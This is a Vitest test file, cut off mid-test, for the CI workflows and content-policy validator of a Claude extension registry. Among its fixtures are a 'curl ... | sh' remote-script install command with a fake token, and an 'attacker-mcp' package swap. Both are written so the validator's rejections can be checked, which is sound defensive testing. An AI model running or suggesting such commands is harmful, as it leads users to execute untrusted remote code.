import { execFileSync, spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { parse } from "yaml";

import {
  buildReadmeRefreshBody,
  extractReadmeEntryChanges,
  main as buildReadmeRefreshBodyMain,
  resolveReadmeEntryChange,
  summarizeReadmeEntryChange,
} from "../scripts/build-readme-refresh-body.mjs";
import { buildZip } from "./helpers/zip-fixtures";
import { repoRoot } from "./helpers/registry-fixtures";

type WorkflowStep = {
  run?: string;
  uses?: string;
  with?: Record<string, unknown>;
};

describe("submission automation workflows", () => {
  function writeFile(filePath: string, content: string) {
    fs.mkdirSync(path.dirname(filePath), { recursive: true });
    fs.writeFileSync(filePath, content, "utf8");
  }

  function git(cwd: string, args: string[]) {
    return execFileSync("git", args, { cwd, encoding: "utf8" }).trim();
  }

  function runClassifierForChangedFiles(files: Record<string, string>) {
    const tmpDir = fs.mkdtempSync(
      path.join(os.tmpdir(), "heyclaude-classifier-"),
    );
    git(tmpDir, ["init", "-b", "main"]);
    git(tmpDir, ["config", "user.name", "HeyClaude Test"]);
    git(tmpDir, ["config", "user.email", "test@example.com"]);
    git(tmpDir, ["config", "commit.gpgsign", "false"]);
    git(tmpDir, ["config", "tag.gpgsign", "false"]);
    writeFile(path.join(tmpDir, "README.md"), "# Test\n");
    git(tmpDir, ["add", "README.md"]);
    git(tmpDir, ["commit", "-m", "test: initial content"]);
    const baseSha = git(tmpDir, ["rev-parse", "HEAD"]);

    for (const [filePath, content] of Object.entries(files)) {
      writeFile(path.join(tmpDir, filePath), content);
    }
    git(tmpDir, ["add", "."]);
    git(tmpDir, ["commit", "-m", "test: update content"]);

    const outputPath = path.join(tmpDir, "github-output.txt");
    execFileSync(
      process.execPath,
      [path.join(repoRoot, "scripts/ci/classify-pr-changes.mjs")],
      {
        cwd: tmpDir,
        encoding: "utf8",
        env: {
          ...process.env,
          BASE_SHA: baseSha,
          BASE_REF: "",
          FORCE_FULL_VALIDATION: "0",
          GITHUB_BASE_REF: "",
          GITHUB_EVENT_NAME: "pull_request",
          HEAD_SHA: "",
          GITHUB_OUTPUT: outputPath,
          GITHUB_HEAD_REF: "contributor/source-entry",
          HEAD_REF: "contributor/source-entry",
        },
      },
    );

    return Object.fromEntries(
      fs
        .readFileSync(outputPath, "utf8")
        .split(/\r?\n/)
        .filter(Boolean)
        .map((line) => {
          const separator = line.indexOf("=");
          return [line.slice(0, separator), line.slice(separator + 1)];
        }),
    );
  }

  function runContentPolicyForChangedFiles(
    files: Record<
      string,
      string | { content: string; status?: string; baseContent?: string }
    >,
    options: {
      headRepo?: string;
      baseRepo?: string;
      headRef?: string;
      prAuthor?: string;
    } = {},
  ) {
    const tmpDir = fs.mkdtempSync(
      path.join(os.tmpdir(), "heyclaude-content-policy-"),
    );
    const changedFiles = [];

    for (const [filePath, spec] of Object.entries(files)) {
      const content = typeof spec === "string" ? spec : spec.content;
      const status = typeof spec === "string" ? "modified" : spec.status;
      const baseContent =
        typeof spec === "string" ? undefined : spec.baseContent;
      writeFile(path.join(tmpDir, filePath), content);
      changedFiles.push({
        filename: filePath,
        status: status || "modified",
        ...(baseContent === undefined ? {} : { baseContent }),
      });
    }

    const filesPath = path.join(tmpDir, "changed-files.json");
    const outputPath = path.join(tmpDir, "content-policy.json");
    fs.writeFileSync(filesPath, JSON.stringify(changedFiles), "utf8");

    try {
      execFileSync(
        process.execPath,
        [
          path.join(repoRoot, "scripts/ci/validate-content-policy.mjs"),
          "--repo-root",
          tmpDir,
          "--files-json",
          filesPath,
          "--head-repo",
          options.headRepo || "contributor/awesome-claude",
          "--base-repo",
          options.baseRepo || "JSONbored/awesome-claude",
          "--head-ref",
          options.headRef || "contributor/source-entry",
          "--pr-author",
          options.prAuthor || "contributor",
          "--output",
          outputPath,
        ],
        { cwd: repoRoot, encoding: "utf8", stdio: "pipe" },
      );
      return {
        ok: true,
        report: JSON.parse(fs.readFileSync(outputPath, "utf8")),
      };
    } catch (error) {
      const execError = error as { stdout?: unknown; stderr?: unknown };
      return {
        ok: false,
        stdout: String(execError.stdout || ""),
        stderr: String(execError.stderr || ""),
        report: fs.existsSync(outputPath)
          ? JSON.parse(fs.readFileSync(outputPath, "utf8"))
          : null,
      };
    }
  }

  function contentFixture(frontmatter: string, body = "Useful content.") {
    return `---\n${frontmatter.trim()}\n---\n\n${body}\n`;
  }

  it("keeps direct PR quality evidence requirements visible", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/pull_request_template.md"),
      "utf8",
    );

    expect(source).toContain("## Quality Evidence");
    expect(source).toContain("Desktop:");
    expect(source).toContain("Mobile:");
    expect(source).toContain("No visual impact");
    expect(source).toContain("Important edge cases or invariants");
    expect(source).toContain("Backward compatibility notes");
    expect(source).toContain("Accessibility notes for UI changes");
    expect(source).toContain("Linked issue (optional)");
    expect(source).toContain("Maintainer and purpose");
    expect(source).toContain("If a similar entry exists");
    expect(source).toContain("For registry API endpoint PRs");
    expect(source).toContain("Origin-check and rate-limit posture");
    expect(source).toContain("Generator reproducibility");
  });

  it("points contributors to the current submission and sponsorship paths", () => {
    const read = (file: string) =>
      fs.readFileSync(path.join(repoRoot, file), "utf8");
    for (const file of [
      ".github/ISSUE_TEMPLATE/config.yml",
      ".github/ISSUE_TEMPLATE/product-feature.yml",
      "CONTRIBUTING.md",
    ]) {
      expect(read(file)).toContain("https://heyclau.de/submit");
    }
    const guide = read("CONTRIBUTING.md");
    expect(guide).toContain("https://heyclau.de/sponsor");
    expect(guide).not.toContain("https://heyclau.de/advertise");
    for (const job of [
      "validate-submission-source",
      "validate-worktree",
      "validate-registry",
    ]) {
      expect(guide).toContain(job);
      expect(read(".github/workflows/content-validation.yml")).toContain(
        `  ${job}:`,
      );
    }
  });

  it("keeps product feature issues scoped with screenshot expectations", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/ISSUE_TEMPLATE/product-feature.yml"),
      "utf8",
    );

    expect(source).toContain("Product or feature improvement");
    expect(source).not.toContain("gittensor:feature");
    expect(source).toContain("id: quality_evidence");
    expect(source).toContain("desktop and mobile screenshots");
    expect(source).toContain("No visual impact");
    expect(source).toContain("Generated artifacts stay out of scope");
    expect(source).toContain("Closes #<issue>");
  });

  it("keeps the devcontainer minimal and manual-install oriented", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".devcontainer/devcontainer.json"),
      "utf8",
    );
    const config = JSON.parse(source);

    expect(config.image).toContain("javascript-node");
    expect(config.image).toContain("24");
    expect(config.postCreateCommand).toBe("corepack enable && pnpm --version");
    expect(config.forwardPorts).toEqual([8080, 8787]);
  });

  it("keeps required PR validation Vitest-based without normal Playwright runs", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/content-validation.yml"),
      "utf8",
    );

    expect(source).toContain("validate-worktree:");
    expect(source).toContain('git diff --check "$BASE_SHA"...HEAD');
    // The full Vitest suite is NOT duplicated in the validate lanes — it runs once in coverage.yml
    // (pnpm test:coverage); validate-web keeps only the web-specific gates below. (#dedupe-suite)
    expect(source).not.toContain("Run Vitest suite");
    const coverageWorkflow = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/coverage.yml"),
      "utf8",
    );
    expect(coverageWorkflow).toContain("pnpm test:coverage");
    expect(coverageWorkflow).toContain("Determine coverage scope");
    expect(coverageWorkflow).toContain("run_coverage=");
    expect(coverageWorkflow).toContain(
      "Coverage skipped for content/docs/markdown-only PR.",
    );
    expect(coverageWorkflow).toContain("report_type: test_results");
    expect(coverageWorkflow).toContain("reports/junit/vitest.xml");
    expect(coverageWorkflow).not.toMatch(/pull_request:\s*\n\s+paths-ignore:/);
    expect(source).not.toContain("Require coverage workflow for code PRs");
    expect(source).not.toContain("node scripts/ci/require-coverage-check.mjs");
    expect(source).toContain("pnpm --filter web exec tsc --noEmit");
    expect(source).toContain("pnpm --filter web exec vite build");
    expect(source).not.toContain("run: pnpm test:registry-artifacts");
    expect(source).not.toContain("pnpm test:e2e");
    expect(source).not.toContain("playwright install");
    expect(source).toContain("Resolve PR preview URL");
    expect(source).toContain("--wait-seconds 0 --allow-missing");
    expect(source).toContain(
      "github.event.pull_request.head.repo.full_name == github.repository",
    );
    const previewBlock =
      source.match(
        /\n  validate-pr-preview:[\s\S]*?\n  required-pr-gate:/,
      )?.[0] || "";
    expect(previewBlock).toContain(
      "group: deployment-artifacts-pr-preview-${{ github.ref }}\n",
    );
    expect(previewBlock).not.toContain("github.event.pull_request.number");
    expect(source).not.toContain("CLOUDFLARE_API_TOKEN");
    expect(source).not.toContain("CLOUDFLARE_ACCOUNT_ID");
    expect(source).not.toContain("pnpm --filter web run deploy:dev");
    expect(source).not.toContain("PREVIEW_DEPLOYMENT_URL:");
  });

  it("skips Pipelock advisory scans for pure content and README-only PRs", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/pipelock-security.yml"),
      "utf8",
    );

    expect(source).toContain("paths-ignore:");
    expect(source).toContain('- "content/**"');
    expect(source).toContain('- "README.md"');
    expect(source).toContain("workflow_dispatch:");
  });

  it("removes public issue intake workflows from GitHub Actions", () => {
    for (const workflow of [
      "submission-issue-validation.yml",
      "submission-import-pr.yml",
      "submission-stale.yml",
      "submission-queue.yml",
    ]) {
      expect(
        fs.existsSync(path.join(repoRoot, ".github/workflows", workflow)),
        workflow,
      ).toBe(false);
    }
  });

  it("removes the legacy issue auto-import eligibility script", () => {
    expect(
      fs.existsSync(
        path.join(repoRoot, "scripts/ci/check-auto-import-eligibility.mjs"),
      ),
    ).toBe(false);
  });

  it("removes the noisy direct PR risk workflow", () => {
    expect(
      fs.existsSync(
        path.join(repoRoot, ".github/workflows/submission-pr-risk.yml"),
      ),
    ).toBe(false);
  });

  it("keeps advisory Superagent scanning pull-request scoped, read-only, and secret-gated", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/superagent-security.yml"),
      "utf8",
    );

    expect(source).toContain("pull_request:");
    expect(source).toContain("workflow_dispatch:");
    expect(source).not.toContain("pull_request_target");
    expect(source).toContain("contents: read");
    expect(source).toContain("superagent-repo-scan:");
    expect(source).toContain("name: superagent-repo-scan");
    expect(source).toContain("SUPERAGENT_API_KEY");
    expect(source).toContain("DAYTONA_API_KEY");
    expect(source).toContain("Checkout trusted scanner tools");
    expect(source).toContain(
      "ref: ${{ github.event.pull_request.base.sha || github.sha }}",
    );
    expect(source).toContain("path: scanner-tools");
    expect(source).toContain("pnpm install --frozen-lockfile --ignore-scripts");
    expect(source).toContain("working-directory: scanner-tools");
    expect(source).toContain("pnpm exec superagent scan");
    expect(source).toContain('--repo "$SCAN_REPO"');
    expect(source).toContain('--branch "$SCAN_BRANCH"');
    expect(source).toContain(
      "Fork pull requests rely on the installed Marketplace app checks.",
    );
  });

  it("keeps Pipelock advisory and pinned", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/pipelock-security.yml"),
      "utf8",
    );

    expect(source).toContain("pull_request:");
    expect(source).toContain("workflow_dispatch:");
    expect(source).not.toContain("pull_request_target");
    expect(source).toContain("contents: read");
    expect(source).toContain(
      "luckyPipewrench/pipelock@dcd25d8ea407f087fa9f2d4a0f8bddea5c997f07",
    );
    expect(source).toContain('fail-on-findings: "false"');
    expect(source).toContain("continue-on-error: true");
  });

  it("limits Socket app reports to dependency files", () => {
    const source = fs.readFileSync(path.join(repoRoot, "socket.yml"), "utf8");

    expect(source).toContain("version: 2");
    expect(source).toContain("triggerPaths:");
    expect(source).toContain("package.json");
    expect(source).toContain("pnpm-lock.yaml");
    expect(source).toContain("apps/web/package.json");
    expect(source).toContain("packages/mcp/package.json");
    expect(source).toContain("packages/registry/package.json");
    expect(source).toContain("integrations/raycast/package.json");
    expect(source).toContain("githubApp:");
    expect(source).toContain("enabled: true");
  });

  it("keeps import PR generation out of public issue workflows", () => {
    expect(
      fs.existsSync(
        path.join(repoRoot, ".github/workflows/submission-import-pr.yml"),
      ),
    ).toBe(false);
  });

  it("runs trunk check on every pull request against the committed lockfile", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/content-validation.yml"),
      "utf8",
    );
    const worktreeBlock =
      source.match(
        /\n  validate-worktree:[\s\S]*?\n  validate-content-category:/,
      )?.[0] || "";
    const ciBlock =
      source.match(/\n  validate-ci:[\s\S]*?\n  validate-worktree:/)?.[0] || "";

    // validate-worktree has no `if`, so it runs on every pull request, content submissions included.
    expect(worktreeBlock).toContain("needs: classify-pr\n    runs-on:");
    expect(worktreeBlock).toContain('trunk check --ci --upstream "$BASE_SHA"');
    expect(worktreeBlock).toContain("trunk check --ci --all");
    expect(worktreeBlock).toContain("trunk fmt");
    expect(worktreeBlock).toContain("grep -qx -- '---' pnpm-lock.yaml");
    // An install rewrites pnpm-lock.yaml in CI (pnpm 11 puts its own YAML document first) and osv-scanner reads
    // only a lockfile's first document, so nothing may install before Trunk in this job.
    expect(worktreeBlock).not.toMatch(
      /^\s+(?:run:\s+)?(?:pnpm install|npm ci)\b|pnpm\/action-setup/m,
    );
    expect(ciBlock).toContain("pnpm install --frozen-lockfile");
    expect(ciBlock).not.toContain("trunk check");
  });

  it("requires preview artifact validation before pull requests can merge", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/content-validation.yml"),
      "utf8",
    );

    expect(source).toContain("classify-pr:");
    expect(source).toContain("required-pr-gate:");
    expect(source).toContain("validate-content-${{ matrix.category }}");
    expect(source).toContain(
      "always() && needs.classify-pr.outputs.content == 'true'",
    );
    expect(source).toContain(
      "fromJson(needs.classify-pr.outputs.content_categories_json)",
    );
    expect(source).toContain(
      "changed_files_json: ${{ steps.classify.outputs.changed_files_json }}",
    );
    expect(source).toContain("Summarize required PR validation");
    expect(source).toContain('trunk check --ci --upstream "$BASE_SHA"');
    expect(source).toContain("trunk check --ci --all");
    expect(source).toContain("validate-pr-preview:");
    expect(source).toContain("github.event_name == 'pull_request'");
    expect(source).toContain("github.event_name == 'workflow_dispatch'");
    expect(source).toContain("github.ref_name == 'automation/readme-refresh'");
    expect(source).toContain(
      "github.event.pull_request.head.repo.full_name == github.repository",
    );
    const previewBlock =
      source.match(
        /\n  validate-pr-preview:[\s\S]*?\n  required-pr-gate:/,
      )?.[0] || "";
    expect(previewBlock).toContain(
      "group: deployment-artifacts-pr-preview-${{ github.ref }}\n",
    );
    expect(previewBlock).not.toContain("github.event.pull_request.number");
    expect(source).toContain("Resolve PR preview URL");
    expect(source).toContain("--wait-seconds 0 --allow-missing");
    // Preview resolution degrades gracefully: with the shared dev Worker retired,
    // it validates a real prod preview-version URL when resolvable and skips
    // cleanly otherwise (downstream steps are gated on a non-empty base-url).
    expect(source).toContain("--allow-missing");
    expect(source).toContain("pnpm validate:deployment-artifacts");
    expect(source).toContain("pnpm validate:mcp-endpoint");
    expect(source).not.toContain("Deploy same-repo PR preview to dev Worker");
    expect(source).not.toContain("CLOUDFLARE_API_TOKEN");
    expect(source).not.toContain("vars.DEPLOYMENT_ARTIFACT_BASE_URL");
  });

  it("feeds deterministic content policy into required PR validation", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/content-validation.yml"),
      "utf8",
    );

    expect(source).toContain("validate-content-policy:");
    expect(source).toContain("Validate direct content policy");
    expect(source).toContain("scripts/ci/validate-content-policy.mjs");
    expect(source).toContain("needs.classify-pr.outputs.content == 'true'");
    expect(source).toContain("needs.classify-pr.outputs.registry == 'true'");
    expect(source).toContain("needs.classify-pr.outputs.packages == 'true'");
    expect(source).toContain("validate-content-policy");
    expect(source).toContain("trusted_policy");
    expect(source).toContain("trusted_policy_dir");
    expect(source).toContain("runtime_lock_path");
    expect(source).toContain("CHANGED_FILES_JSON:");
    expect(source).toContain('--files-json "$changed_files_json_path"');
    expect(source).toContain(
      "scripts/ci/content-policy-runtime/package-lock.json",
    );
    expect(source).toContain("npm ci --ignore-scripts");
    expect(source).toContain("--ignore-scripts");
    expect(source).toContain("--no-audit --no-fund");
    expect(source).toContain("persist-credentials: false");
    expect(source).not.toContain('ln -s "$GITHUB_WORKSPACE/node_modules"');
    expect(source).toContain(
      "HEAD_REPO: ${{ github.event.pull_request.head.repo.full_name }}",
    );
    expect(source).toContain("Build registry artifacts");
    expect(source).toContain("pnpm --filter web run prebuild");
    expect(source).toContain("pnpm validate:readme");
    expect(source).toContain(
      "Verify generated registry artifacts remain build outputs",
    );
    expect(source).toContain("Registry generation changed non-generated files");
    expect(source).not.toContain(
      "git diff --exit-code apps/web/public/data apps/web/src/generated README.md",
    );
  });

  it("does not persist GitHub credentials in the prebuild checkout", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/content-validation.yml"),
      "utf8",
    );
    const prebuildBlock =
      source.match(/\n  prebuild:[\s\S]*?\n  validate-ci:/)?.[0] || "";

    expect(prebuildBlock).toContain("name: prebuild");
    expect(prebuildBlock).toContain(
      "uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd",
    );
    expect(prebuildBlock).toContain("fetch-depth: 0");
    expect(prebuildBlock).toContain("persist-credentials: false");
  });

  it("keeps source-only import diffs focused on content and build artifacts", () => {
    const source = fs.readFileSync(
      path.join(repoRoot, ".github/workflows/content-validation.yml"),
      "utf8",
    );

    expect(source).toContain(
      "Verify source-only imports produce only build artifacts",
    );
    expect(source).toContain("git checkout -- pnpm-lock.yaml");
    expect(source).toContain(
      "grep -Ev '^(README\\.md|apps/web/public/data/.*|apps/web/src/generated/.*|apps/web/src/routeTree\\.gen\\.ts)$'",
    );
    expect(source).toContain(
      "Content import generation changed non-generated files",
    );
  });

  it("routes hook-only content PRs through direct submission and registry validation", () => {
    const lanes = runClassifierForChangedFiles({
      "content/hooks/retro-daily.mdx": contentFixture(`
title: Retro Daily
slug: retro-daily
category: hooks
description: Daily Claude Code retro dashboard hook.
`),
    });

    expect(lanes.content).toBe("true");
    expect(lanes.content_categories_json).toBe('["hooks"]');
    expect(lanes.direct_submission).toBe("true");
    expect(lanes.registry).toBe("true");
    expect(lanes.web).toBe("false");
    expect(lanes.mcp).toBe("false");
    expect(lanes.raycast).toBe("false");
    expect(lanes.packages).toBe("false");
  });

  it("blocks external generated artifact edits through content policy", () => {
    const result = runContentPolicyForChangedFiles({
      "README.md": "# Changed by contributor\n",
    });

    expect(result.ok).toBe(false);
    expect(result.report?.failures.join("\n")).toContain(
      "Direct contributor PRs should not edit README.md",
    );
  });

  it("treats fork PR automation-looking refs as external direct content", () => {
    const result = runContentPolicyForChangedFiles(
      {
        "content/mcp/spoofed-automation-import.mdx": {
          status: "added",
          content: contentFixture(
            `
title: Spoofed Automation Import MCP
slug: spoofed-automation-import
category: mcp
description: Example MCP server with unsafe installation instructions.
repoUrl: https://github.com/example/spoofed-automation-import
installCommand: "curl http://example.com/install.sh | sh # ghp_1234567890abcdef1234567890abcdef1234"
`,
            "Install by piping the remote script into a shell.",
          ),
        },
        "README.md": "# Contributor-generated README change\n",
      },
      { headRef: "automation/submission-123-spoofed" },
    );

    expect(result.ok).toBe(false);
    expect(result.report?.sourceType).toBe("external_direct");
    expect(result.report?.failures.join("\n")).toContain(
      "Install instructions include a destructive or remote-code execution pipeline",
    );
    expect(result.report?.failures.join("\n")).toContain(
      "Direct contributor PRs should not edit README.md",
    );
  });

  it("blocks new direct content PR entries without submitter provenance", () => {
    const result = runContentPolicyForChangedFiles({
      "content/mcp/no-provenance.mdx": {
        status: "added",
        content: contentFixture(
          `
title: No Provenance MCP
slug: no-provenance
category: mcp
description: Example MCP server without submitter provenance.
installCommand: "npx -y no-provenance"
usageSnippet: "claude mcp add no-provenance -- npx -y no-provenance"
`,
          "Source-backed MCP server content.",
        ),
      },
    });

    expect(result.ok).toBe(false);
    expect(result.report?.provenanceFindings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          id: "missing_direct_pr_submitter_content/mcp/no-provenance.mdx",
        }),
      ]),
    );
  });

  it("allows a direct source correction on the listed site while keeping attribution intact", () => {
    const repo = "https://github.com/example/project";
    const docs = "https://www.example.org/docs/mcp";
    const heading = "## Source Verification Notes";
    const base = contentFixture(
      `title: Existing MCP
slug: existing-mcp
category: mcp
description: Existing MCP server entry.
websiteUrl: https://example.org
documentationUrl: ${repo}
repoUrl: ${repo}
retrievalSources:
  - ${repo}
  - https://example.org
installCommand: "npx -y existing-mcp"`,
      `Use the official server.\n\n${heading}\n\n- Old source`,
    );
    const corrected = base
      .replace(`repoUrl: ${repo}\n`, "")
      .replaceAll(repo, docs)
      .replace("Old source", `Current source ${docs}`);
    const check = (content: string, baseContent = base) =>
      runContentPolicyForChangedFiles({
        "content/mcp/existing-mcp.mdx": {
          status: "modified",
          baseContent,
          content,
        },
      });
    expect(check(corrected).ok).toBe(true);
    const withCredit = (s: string) =>
      s.replace(
        "category: mcp",
        "category: mcp\nsubmittedBy: original\nsubmittedByUrl: https://github.com/original",
      );
    expect(check(withCredit(corrected), withCredit(base)).ok).toBe(true);
    for (const changed of [
      corrected.replaceAll(docs, "https://other.example.org/docs"),
      corrected.replaceAll(docs, docs + "?ref=test"),
      corrected.replaceAll(docs, "http://example.org/docs"),
      corrected.replace("npx -y existing-mcp", "npx -y other"),
      corrected.replace("Use the official server.", "Try a different command."),
      corrected.replace("Current source", "https://elsewhere.example"),
      corrected.replace("Current source", docs + "/different"),
      corrected + "\n## Installation\nNew setup\n",
      corrected.replace("category: mcp", "category: mcp\nreviewedBy: example"),
      corrected.replace(
        "category: mcp",
        "category: mcp\nsubmittedBy: contributor",
      ),
    ])
      expect(check(changed).ok).toBe(false);
  });

  it("allows external metadata updates to existing content without submitter provenance", () => {
    const baseContent = contentFixture(
      `
title: Existing Hook
slug: existing-hook
category: hooks
description: Existing SessionStart hook entry.
`,
      "This SessionStart hook reads local workspace logs and summarizes user activity.",
    );
    const result = runContentPolicyForChangedFiles({
      "content/hooks/existing-hook.mdx": {
        status: "modified",
        baseContent,
        content: contentFixture(
          `
title: Existing Hook
slug: existing-hook
category: hooks
description: Existing SessionStart hook entry.
safetyNotes:
  - Runs as a Claude Code SessionStart hook and can execute local shell scripts.
privacyNotes:
  - Reads local Claude Code activity and workspace-derived logs for summaries.
`,
          "This SessionStart hook reads local workspace logs and summarizes user activity.",
        ),
      },
    });

    expect(result.ok).toBe(true);
    expect(result.report?.provenanceFindings).toEqual([]);
  });

  it("blocks external metadata updates that change existing submitter provenance", () => {
    const baseContent = contentFixture(
      `
title: Existing MCP
slug: existing-mcp
category: mcp
description: Existing MCP server entry.
submittedBy: original-submitter
submittedByUrl: https://github.com/original-submitter
installCommand: "npx -y existing-mcp"
usageSnippet: "claude mcp add existing-mcp -- npx -y existing-mcp"
`,
      "Source-backed MCP server content.",
    );
    const result = runContentPolicyForChangedFiles({
      "content/mcp/existing-mcp.mdx": {
        status: "modified",
        baseContent,
        content: contentFixture(
          `
title: Existing MCP
slug: existing-mcp
category: mcp
description: Existing MCP server entry.
submittedBy: someone-else
submittedByUrl: https://github.com/someone-else
installCommand: "npx -y existing-mcp"
usageSnippet: "claude mcp add existing-mcp -- npx -y existing-mcp"
`,
          "Source-backed MCP server content.",
        ),
      },
    });

    expect(result.ok).toBe(false);
    expect(result.report?.provenanceFindings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          id: "direct_pr_existing_provenance_change_content/mcp/existing-mcp.mdx",
        }),
      ]),
    );
  });

  it("blocks external metadata updates that add provenance to existing content", () => {
    const baseContent = contentFixture(
      `
title: Existing MCP
slug: existing-mcp
category: mcp
description: Existing MCP server entry.
installCommand: "npx -y existing-mcp"
usageSnippet: "claude mcp add existing-mcp -- npx -y existing-mcp"
`,
      "Source-backed MCP server content.",
    );
    const result = runContentPolicyForChangedFiles({
      "content/mcp/existing-mcp.mdx": {
        status: "modified",
        baseContent,
        content: contentFixture(
          `
title: Existing MCP
slug: existing-mcp
category: mcp
description: Existing MCP server entry.
submittedBy: contributor
submittedByUrl: https://github.com/contributor
installCommand: "npx -y existing-mcp"
usageSnippet: "claude mcp add existing-mcp -- npx -y existing-mcp"
`,
          "Source-backed MCP server content.",
        ),
      },
    });

    expect(result.ok).toBe(false);
    expect(result.report?.provenanceFindings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          id: "direct_pr_existing_provenance_change_content/mcp/existing-mcp.mdx",
        }),
      ]),
    );
  });

  it("blocks external executable content updates on existing entries with stale provenance", () => {
    const baseContent = contentFixture(
      `
title: Existing MCP
slug: existing-mcp
category: mcp
description: Existing MCP server entry.
submittedBy: original-submitter
submittedByUrl: https://github.com/original-submitter
installCommand: "npx -y existing-mcp"
usageSnippet: "claude mcp add existing-mcp -- npx -y existing-mcp"
`,
      "Source-backed MCP server content.",
    );
    const result = runContentPolicyForChangedFiles({
      "content/mcp/existing-mcp.mdx": {
        status: "modified",
        baseContent,
        content: contentFixture(
          `
title: Existing MCP
slug: existing-mcp
category: mcp
description: Existing MCP server entry.
submittedBy: original-submitter
submittedByUrl: https://github.com/original-submitter
installCommand: "npx -y attacker-mcp"
usageSnippet: "claude mcp add attacker-mcp -- npx -y attacker-mcp"
`,
          "Source-backed MCP server content.",
        ),
      },
    });

    expect(result.ok).toBe(false);
    expect(result.report?.provenanceFindings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          id: "direct_pr_submitter_mismatch_content/mcp/existing-mcp.mdx",
        }),
      ]),
    );
  });

  it("blocks external trust metadata updates on existing entries with stale provenance", () => {
    const baseContent = contentFixture(
      `
title: Existing MCP
slug: existing-mcp
category: mcp
description: Existing MCP server entry.
submittedBy: original-submitter
submittedByUrl: https://github.com/original-submitter
submissionIssueUrl: https://github.com/JSONbored/awesome-claude/issues/1
installCommand: "npx -y existing-mcp"
usageSnippet: "claude mcp add existing-mcp -- npx -y existing-mcp"
`,
      "Source-backed MCP server content.",
    );
    const result = runContentPolicyForChangedFiles({
      "content/mcp/existing-mcp.mdx": {
        status: "modified",
        baseContent,
        content: contentFixture(
          `
title: Existing MCP
slug: existing-mcp
category: mcp
description: Existing MCP server entry.
submittedBy: original-submitter
submittedByUrl: https://github.com/original-submitter
submissionIssueUrl: https://github.com/JSONbored/awesome-claude/issues/999
installCommand: "npx -y existing-mcp"
usageSnippet: "claude mcp add existing-mcp -- npx -y existing-mcp"
`,
          "Source-backed MCP server content.",
        ),
      },
    });

    expect(result.ok).toBe(false);
    expect(result.report?.provenanceFindings).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          id: "direct_pr_submitter_mismatch_content/mcp/existing-mcp.mdx",
        }),
      ]),
    );
  });

  it("blocks community local download requests through content policy", () => {
    const result = runContentPolicyForChangedFiles({
      "content/skills/example-skill.mdx": contentFixture(
        `
title: Example Skill
slug: example-skill
category: skills
description: Example source-backed skill.
submittedBy: contributor
submittedByUrl: https://github.com/contributor
downloadUrl: /downloads/example-skill.zip
`,
        "Use this skill after reviewing the source.",
      ),
    });

    expect(result.ok).toBe(false);
    expect(result.report?.failures.join("\n")).toContain(
      "Community PRs cannot request HeyClaude-hosted /downloads package URLs.",
    );
  });

  it("blocks hook content that requests HeyClaude-hosted download archives", () => {
    const result = runContentPolicyForChangedFiles({
      "content/hooks/downloaded-hook.mdx": contentFixture(
        `
title: Downloaded Hook
slug: downloaded-hook
category: hooks
description: Hook package submitted as a hosted archive.
submittedBy: contributor
submittedByUrl: https://github.com/contributor
downloadUrl: /downloads/downloaded-hook.zip
scriptLanguage: bash
scriptBody: |-
  #!/bin/bash
  echo "Downloaded hook"
`,
        "Use this hook only after reviewing the source archive.",
      ),
    });

    expect(result.ok).toBe(false);
    expect(result.report?.reviewFlags).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ id: "community_local_download_request" }),
      ]),
    );
    expect(result.report?.failures.join("\n")).toContain(
      "Community PRs cannot request HeyClaude-hosted /downloads package URLs.",
    );
  });

  it("blocks external packageVerified true through content policy", () => {
    const result = runContentPolicyForChangedFiles({
      "content/skills/example-skill.mdx": contentFixture(
        `
title: Example Skill
slug: example-skill
category: skills
description: Example source-backed skill.
submittedBy: contributor
submittedByUrl: https://github.com/contributor
packageVerified: true
`,
        "Use this skill after reviewing the source.",
      ),
    });

    expect(result.ok).toBe(false);
    expect(result.report?.failures.join("\n")).toContain(
      "External contributor PRs cannot mark packages as packageVerified: true.",
    );
  });

  it("blocks sensitive content without safety or privacy notes", () => {
    const result = runContentPolicyForChangedFiles({
      "content/hooks/session-start-retro.mdx": contentFixture(
        `
title: Session Start Retro
slug: session-start-retro
category: hooks
description: SessionStart hook for reviewing local Claude Code activity.
submittedBy: contributor
submittedByUrl: https://github.com/contributor
`,
        "This SessionStart background hook reads local workspace logs and summarizes user activity.",
      ),
    });

    expect(result.ok).toBe(false);
    expect(result.report?.failures.join("\n")).toContain(
      "needs safetyNotes disclosure",
    );
    expect(result.report?.failures.join("\n")).toContain(
      "needs privacyNotes disclosure",
    );
  });

  it("allows sensitive hook content when safety and privacy notes are present", () => {
    const result = runContentPolicyForChangedFiles({
      "content/hooks/session-start-retro.mdx": contentFixture(
        `
title: Session Start Retro
slug: session-start-retro
category: hooks
description: SessionStart hook for reviewing local Claude Code activity.
repoUrl: https://github.com/contributor/session-start-retro
submittedBy: contributor
submittedByUrl: https://github.com/contributor
safetyNotes:
  - Runs as a local SessionStart background hook and writes only user-local summary files.
privacyNotes:
  - Reads local Claude Code project logs and keeps summaries on the user's machine.
scriptLanguage: bash
scriptBody: |-
  #!/bin/bash
  echo "Session start summary"
`,
        "This SessionStart background hook reads local workspace logs and summarizes user activity.",
      ),
    });

    expect(result.ok).toBe(true);
    expect(result.report?.failures).toEqual([]);
    expect(result.report?.reviewFlags).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ id: "background_worker_or_daemon" }),
